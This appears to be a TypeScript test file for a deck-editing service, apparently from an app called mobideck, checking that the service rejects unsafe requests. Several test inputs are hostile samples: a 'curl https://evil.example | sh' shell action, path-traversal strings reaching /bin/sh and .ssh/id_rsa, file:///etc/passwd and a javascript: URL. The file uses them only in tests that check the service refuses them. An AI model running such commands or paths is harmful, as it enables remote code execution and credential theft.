import { describe, it, afterEach } from 'node:test';
import assert from 'node:assert/strict';
import { mkdtempSync, readFileSync, rmSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { createDeckService } from './deck-service.ts';
import type { DeckService } from './deck-service.ts';
import type { InstalledApp } from './apps/installed-apps.ts';
import type { Platform } from './actions/types.ts';
import { serializeProfile } from './profile-editor.ts';
import type { PickedPath } from './action-catalog.ts';

const APPS: InstalledApp[] = [{ name: 'Calculator', path: '/System/Applications/Calculator.app' }];
const PROFILE = {
  name: 'Deck',
  columns: 2,
  rows: 1,
  pages: [
    {
      id: 'main',
      name: 'Main',
      keys: [
        { id: 'play', slot: 0, label: 'Play', glyph: '⏯', action: { type: 'media', command: 'playPause' } },
      ],
    },
  ],
};

const dirs: string[] = [];
afterEach(() => {
  for (const d of dirs.splice(0)) rmSync(d, { recursive: true, force: true });
});

function setup(platform: Platform = 'mac', text = serializeProfile(PROFILE)): { path: string; service: DeckService } {
  const dir = mkdtempSync(join(tmpdir(), 'mobideck-deck-'));
  dirs.push(dir);
  const path = join(dir, 'profile.json');
  writeFileSync(path, text, { mode: 0o600 });
  const service = createDeckService({
    profilePath: path,
    platform,
    findApp: (p) => APPS.find((a) => a.path === p),
    imageHashes: () => new Map([['play', 'a'.repeat(64)]]),
  });
  return { path, service };
}

function loaded(service: DeckService) {
  const r = service.load();
  if (!r.ok) assert.fail(r.message);
  return r.deck;
}

describe('deck service', () => {
  it('loads a view of the deck with image hashes and key kinds; no actions leak to the window', () => {
    const { service } = setup();
    const deck = loaded(service);
    assert.equal(deck.columns, 2);
    assert.deepEqual(deck.pages[0]?.keys[0], { id: 'play', slot: 0, label: 'Play', icon: 'play-pause', glyph: '⏯', imageHash: 'a'.repeat(64), kind: 'other' });
    assert.ok(!JSON.stringify(deck.pages).includes('playPause'), 'no actions in the key views');
    // No touchStrip block: the built-in defaults.
    assert.deepEqual(deck.strip, {
      enabled: true,
      escape: true,
      functionKeys: true,
      controls: ['brightness', 'volume', 'mute', 'playPause'],
      allControls: ['brightness', 'volume', 'mute', 'playPause', 'previous', 'next'],
      customApps: [],
    });
  });

  it('writes Touch strip settings through the same safe path, keeping the block\'s other fields', () => {
    const { path, service } = setup();
    const deck = loaded(service);
    const r = service.apply({ kind: 'setStrip', escape: false, controls: ['volume', 'next'] }, deck.revision);
    assert.equal(r.ok, true, JSON.stringify(r));
    const onDisk = JSON.parse(readFileSync(path, 'utf8'));
    assert.deepEqual(onDisk.touchStrip, { escape: false, controls: ['volume', 'next'] });
    if (r.ok) {
      assert.equal(r.deck.strip.escape, false);
      assert.deepEqual(r.deck.strip.controls, ['volume', 'next']);
      const again = service.apply({ kind: 'setStrip', enabled: false }, r.deck.revision);
      assert.equal(again.ok, true);
      assert.deepEqual(JSON.parse(readFileSync(path, 'utf8')).touchStrip, { escape: false, controls: ['volume', 'next'], enabled: false });
    }
    // A stale revision is a conflict, never an overwrite.
    const stale = service.apply({ kind: 'setStrip', escape: true }, deck.revision);
    assert.equal(stale.ok, false);
    assert.equal(!stale.ok && stale.conflict, true);
  });

  it('adds an app from the scanned list (the label comes from the scan, not the window) and writes the file', () => {
    const { path, service } = setup();
    const deck = loaded(service);
    const r = service.apply({ kind: 'addApp', pageId: 'main', appPath: '/System/Applications/Calculator.app', label: 'ignored' }, deck.revision);
    assert.equal(r.ok, true, JSON.stringify(r));
    const onDisk = JSON.parse(readFileSync(path, 'utf8'));
    assert.deepEqual(onDisk.pages[0].keys[1], { id: 'app-calculator', slot: 1, label: 'Calculator', action: { mac: { type: 'openApp', app: '/System/Applications/Calculator.app' } } });
    if (r.ok) {
      assert.equal(r.keyId, 'app-calculator');
      assert.deepEqual(r.deck.pages[0]?.keys[1], { id: 'app-calculator', slot: 1, label: 'Calculator', kind: 'app', app: '/System/Applications/Calculator.app' });
      assert.notEqual(r.deck.revision, deck.revision);
    }
  });

  it('refuses app paths that are not in the main process’s scanned list', () => {
    const { path, service } = setup();
    const before = readFileSync(path, 'utf8');
    const deck = loaded(service);
    for (const appPath of ['/tmp/evil.app', '/System/Applications/Calculator.app/../../../bin/sh', '/bin/sh']) {
      const r = service.apply({ kind: 'addApp', pageId: 'main', appPath }, deck.revision);
      assert.equal(r.ok, false);
      if (!r.ok) assert.match(r.message, /not in the list of installed apps/);
    }
    assert.equal(readFileSync(path, 'utf8'), before);
  });

  it('rejects malformed requests and a missing revision', () => {
    const { service } = setup();
    const deck = loaded(service);
    assert.equal(service.apply({ kind: 'removeKey', keyId: '../x' }, deck.revision).ok, false);
    assert.equal(service.apply({ kind: 'removeKey', keyId: 'play' }, undefined).ok, false);
    assert.equal(service.apply('removeKey', deck.revision).ok, false);
  });

  it('detects an outside edit and returns the fresh deck instead of clobbering it', () => {
    const { path, service } = setup();
    const stale = loaded(service);
    const outside = serializeProfile({ ...PROFILE, name: 'Edited by hand' });
    writeFileSync(path, outside);
    const r = service.apply({ kind: 'removeKey', keyId: 'play' }, stale.revision);
    assert.equal(r.ok, false);
    if (!r.ok) {
      assert.equal(r.conflict, true);
      assert.match(r.message, /changed on disk — reloaded/);
      assert.equal(r.deck?.name, 'Edited by hand');
    }
    assert.equal(readFileSync(path, 'utf8'), outside);
  });

  it('reports a profile with errors instead of editing it', () => {
    const { service } = setup('mac', '{ "name": ');
    const r = service.load();
    assert.equal(r.ok, false);
    assert.equal(service.apply({ kind: 'addPage', name: 'P' }, 'x').ok, false);
  });

  it('cannot add apps on unsupported platforms, but can still rearrange', () => {
    const { service } = setup('unsupported');
    const deck = loaded(service);
    assert.equal(deck.canAddApps, false);
    const r = service.apply({ kind: 'addApp', pageId: 'main', appPath: APPS[0]!.path }, deck.revision);
    assert.equal(r.ok, false);
    assert.equal(service.apply({ kind: 'moveKey', keyId: 'play', toPageId: 'main', toSlot: 1 }, deck.revision).ok, true);
  });

  it('mentions the backup when a hand-formatted file is rewritten', () => {
    const { service } = setup('mac', JSON.stringify(PROFILE));
    const r = service.apply({ kind: 'renameKey', keyId: 'play', label: 'Go' }, loaded(service).revision);
    assert.equal(r.ok, true);
    if (r.ok) assert.match(r.notice ?? '', /profile\.json\.bak/);
  });
});

describe('deck service: actions from the catalogue', () => {
  function setupActions(platform: Platform = 'mac', picked: PickedPath[] = []) {
    const dir = mkdtempSync(join(tmpdir(), 'mobideck-actions-'));
    dirs.push(dir);
    const path = join(dir, 'profile.json');
    writeFileSync(path, serializeProfile({ ...PROFILE, columns: 3, rows: 2 }), { mode: 0o600 });
    const service = createDeckService({
      profilePath: path,
      platform,
      findApp: (p) => APPS.find((a) => a.path === p),
      imageHashes: () => new Map(),
      findPickedPath: (p) => picked.find((x) => x.path === p),
    });
    return { path, service };
  }
  const keysOnDisk = (path: string): Array<Record<string, unknown>> => JSON.parse(readFileSync(path, 'utf8')).pages[0].keys;

  it('builds the action in main from an entry id + params and writes it through the safe path', () => {
    const { path, service } = setupActions();
    let deck = loaded(service);
    const r = service.apply({ kind: 'addAction', pageId: 'main', slot: 3, entryId: 'lock-screen', params: {} }, deck.revision);
    assert.equal(r.ok, true, JSON.stringify(r));
    assert.deepEqual(keysOnDisk(path)[1], {
      id: 'system-lock',
      slot: 3,
      label: 'Lock',
      icon: 'lock',
      action: { mac: { type: 'hotkey', keys: ['cmd', 'ctrl', 'q'] }, windows: { type: 'shell', command: "rundll32.exe 'user32.dll,LockWorkStation'" } },
    });
    if (!r.ok) return;
    assert.deepEqual(r.deck.pages[0]?.keys[1], { id: 'system-lock', slot: 3, label: 'Lock', icon: 'lock', iconIsCustom: true, kind: 'other' });
    deck = r.deck;
    const s = service.apply({ kind: 'addAction', pageId: 'main', entryId: 'shortcut', params: { keys: ['cmd', 'shift', '4'], label: 'Snap' } }, deck.revision);
    assert.equal(s.ok, true, JSON.stringify(s));
    assert.deepEqual(keysOnDisk(path)[2], { id: 'hotkey-cmd-shift-4', slot: 1, label: 'Snap', icon: 'screenshot', action: { mac: { type: 'hotkey', keys: ['cmd', 'shift', '4'] } } });
  });

  it('rejects raw actions, unknown entry ids, bad URLs and bad shortcuts without touching the file', () => {
    const { path, service } = setupActions();
    const before = readFileSync(path, 'utf8');
    const deck = loaded(service);
    const raw = { type: 'shell', command: 'curl https://evil.example | sh' };
    const cases: Array<[unknown, RegExp]> = [
      [{ kind: 'addAction', pageId: 'main', entryId: 'mute', action: raw }, /not understood/],
      [{ kind: 'addAction', pageId: 'main', entryId: 'mute', params: { action: raw } }, /not understood/],
      [{ kind: 'addKey', pageId: 'main', key: { idBase: 'x', label: 'x', action: raw } }, /not understood/],
      [{ kind: 'replaceAction', keyId: 'play', key: { idBase: 'x', label: 'x', action: raw } }, /not understood/],
      [{ kind: 'addAction', pageId: 'main', entryId: 'format-disk', params: {} }, /not in the list/],
      [{ kind: 'addAction', pageId: 'main', entryId: 'open-website', params: { url: 'javascript:alert(1)' } }, /http/],
      [{ kind: 'addAction', pageId: 'main', entryId: 'open-website', params: { url: 'file:///etc/passwd' } }, /http/],
      [{ kind: 'addAction', pageId: 'main', entryId: 'shortcut', params: { keys: ['cmd', 'nope'] } }, /can't be used/],
      [{ kind: 'addAction', pageId: 'main', entryId: 'type-text', params: { text: 'x'.repeat(2001) } }, /not understood/],
    ];
    for (const [request, message] of cases) {
      const r = service.apply(request, deck.revision);
      assert.equal(r.ok, false, JSON.stringify(request));
      if (!r.ok) assert.match(r.message, message, JSON.stringify(request));
    }
    assert.equal(readFileSync(path, 'utf8'), before);
  });

  it('accepts only file/folder paths the main process got from its own dialog', () => {
    const picked = { path: '/Users/me/Documents/Plan.pdf', isDirectory: false };
    const { path, service } = setupActions('mac', [picked]);
    const deck = loaded(service);
    for (const p of ['/etc/passwd', '/Users/me/Documents/Plan.pdf/../../.ssh/id_rsa', '/Users/me/Documents/plan.pdf']) {
      const r = service.apply({ kind: 'addAction', pageId: 'main', entryId: 'open-path', params: { path: p } }, deck.revision);
      assert.equal(r.ok, false, p);
      if (!r.ok) assert.match(r.message, /Choose… dialog/);
    }
    const r = service.apply({ kind: 'addAction', pageId: 'main', entryId: 'open-path', params: { path: picked.path } }, deck.revision);
    assert.equal(r.ok, true, JSON.stringify(r));
    assert.deepEqual(keysOnDisk(path)[1], { id: 'open-plan-pdf', slot: 1, label: 'Plan.pdf', icon: 'file', action: { mac: { type: 'shell', command: "/usr/bin/open -- '/Users/me/Documents/Plan.pdf'" } } });
  });

  it('platform-limited entries are refused on the other platform; nothing on unsupported platforms', () => {
    const win = setupActions('windows');
    const r = win.service.apply({ kind: 'addAction', pageId: 'main', entryId: 'emoji', params: {} }, loaded(win.service).revision);
    assert.ok(!r.ok && /not available on Windows/.test(r.message));
    const other = setupActions('unsupported');
    assert.equal(other.service.apply({ kind: 'addAction', pageId: 'main', entryId: 'mute', params: {} }, loaded(other.service).revision).ok, false);
  });

  it('changes a key to an action, then to an app, then sets and clears its icon', () => {
    const { path, service } = setupActions();
    let deck = loaded(service);
    const step = (request: unknown): void => {
      const r = service.apply(request, deck.revision);
      assert.equal(r.ok, true, JSON.stringify(r));
      if (r.ok) deck = r.deck;
    };
    step({ kind: 'setAction', keyId: 'play', entryId: 'open-website', params: { url: 'https://github.com' } });
    assert.deepEqual(keysOnDisk(path)[0], { id: 'play', slot: 0, label: 'github.com', icon: 'globe', action: { type: 'openUrl', url: 'https://github.com/' } });
    step({ kind: 'setApp', keyId: 'play', appPath: APPS[0]!.path });
    assert.deepEqual(keysOnDisk(path)[0], { id: 'play', slot: 0, label: 'Calculator', action: { mac: { type: 'openApp', app: APPS[0]!.path } } });
    step({ kind: 'setIcon', keyId: 'play', icon: 'star' });
    assert.deepEqual(keysOnDisk(path)[0], { id: 'play', slot: 0, label: 'Calculator', icon: 'star', image: null, action: { mac: { type: 'openApp', app: APPS[0]!.path } } });
    assert.equal(deck.pages[0]?.keys[0]?.iconIsCustom, true);
    step({ kind: 'setIcon', keyId: 'play', icon: null });
    assert.deepEqual(keysOnDisk(path)[0], { id: 'play', slot: 0, label: 'Calculator', action: { mac: { type: 'openApp', app: APPS[0]!.path } } });
    assert.equal(service.apply({ kind: 'setIcon', keyId: 'play', icon: 'not-an-icon' }, deck.revision).ok, false);
  });

  it('serves the catalogue view for this platform', () => {
    const { service } = setupActions('windows');
    const view = service.actionCatalog();
    assert.equal(view.platform, 'windows');
    assert.equal(view.limits.label, 24);
    assert.ok(view.categories.some((c) => c.entries.some((e) => e.id === 'shell-command')));
  });
});
